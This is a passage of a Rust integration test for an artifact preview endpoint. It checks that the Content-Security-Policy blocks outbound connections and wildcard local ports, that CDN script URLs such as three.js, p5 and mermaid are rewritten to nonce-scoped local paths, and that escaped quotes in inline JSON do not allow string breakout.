    //    to exact host + `/api/artifacts/preview-libs/{nonce}/` (no wildcard ports!)
    let stage_resp: Value = client
        .post(format!("{base}/api/artifacts/preview-stage"))
        .bearer_auth("v0519-secret-token")
        .json(&json!({
            "content": "<script type=\"importmap\">{\"imports\":{\"three\":\"https://cdn.jsdelivr.net/npm/three@0.187.0/build/three.module.min.js\",\"oc\":\"https://cdn.jsdelivr.net/npm/three@0.187.0/examples/jsm/controls/OrbitControls.js\"}}</script><script src=\"/api/artifacts/preview-libs/mermaid.min.js\"></script><script src=\"https://cdn.jsdelivr.net/npm/p5@2.4.0/lib/p5.min.js\"></script><script src=\"https://cdn.jsdelivr.net/npm/three@0.187.0/build/three.min.js\"></script><script>const src=\"A[\\\"https://cdn.jsdelivr.net/npm/three@0.187.0/examples/jsm/controls/OrbitControls.js?x=1\\\"]\";</script>"
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(stage_resp["ok"], true);
    let url = stage_resp["url"].as_str().unwrap();
    let render_resp = client
        .get(format!("{base}{url}"))
        .send()
        .await
        .unwrap();
    assert_eq!(render_resp.status(), StatusCode::OK);
    let csp = render_resp
        .headers()
        .get("content-security-policy")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    assert!(csp.contains("connect-src 'none'"), "connect-src must stay none: {csp}");
    assert!(
        !csp.contains("127.0.0.1:*") && !csp.contains("localhost:*"),
        "CSP must never allow wildcard local ports: {csp}"
    );
    assert!(
        csp.contains(&format!("/api/artifacts/preview-libs/{nonce}/")),
        "CSP must scope script-src to exact boot-nonce preview-libs prefix: {csp}"
    );
    let body = render_resp.text().await.unwrap();
    assert!(body.contains(&format!("/api/artifacts/preview-libs/{nonce}/three.module.min.js")));
    assert!(body.contains(&format!("/api/artifacts/preview-libs/{nonce}/OrbitControls.js")));
    assert!(body.contains(&format!("/api/artifacts/preview-libs/{nonce}/mermaid.min.js")));
    assert!(body.contains(&format!("/api/artifacts/preview-libs/{nonce}/p5.min.js")));
    // Classic UMD `three.min.js` must NOT be corrupted into an ES module import
    assert!(body.contains("https://cdn.jsdelivr.net/npm/three@0.187.0/build/three.min.js"));
    // Backslash escape before quote inside JSON string must remain intact (no string breakout!)
    assert!(
        body.contains(&format!("/api/artifacts/preview-libs/{nonce}/OrbitControls.js\\\"")),
        "JSON backslash escape before quote was eaten! body={body}"
    );

    handle.abort();
}
